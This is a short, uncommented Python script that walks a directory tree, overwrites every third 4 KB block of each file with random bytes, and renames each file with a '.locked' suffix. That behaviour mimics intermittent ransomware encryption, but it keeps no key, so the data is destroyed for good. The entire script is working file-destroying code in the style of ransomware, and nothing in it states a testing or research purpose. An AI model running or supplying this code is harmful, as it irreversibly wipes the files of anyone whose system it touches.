#!/usr/bin/python3
import os
import sys

root = sys.argv[1]
block = 4096
period = int(sys.argv[2]) if len(sys.argv) > 2 else 3
suffix = sys.argv[3] if len(sys.argv) > 3 else ".locked"

for dirpath, dirnames, filenames in os.walk(root, topdown=True, followlinks=False):
    dirnames.sort()
    filenames.sort()

    for name in filenames:
        path = os.path.join(dirpath, name)

        if not os.path.isfile(path):
            continue

        if path.endswith(suffix):
            continue

        renamed_path = path + suffix

        try:
            with open(path, "r+b") as f:
                idx = 0

                while True:
                    pos = f.tell()
                    data = f.read(block)

                    if not data:
                        break

                    if idx % period == 0:
                        f.seek(pos)
                        f.write(os.urandom(len(data)))

                    idx += 1

            os.rename(path, renamed_path)

        except (PermissionError, FileNotFoundError, IsADirectoryError, OSError):
            continue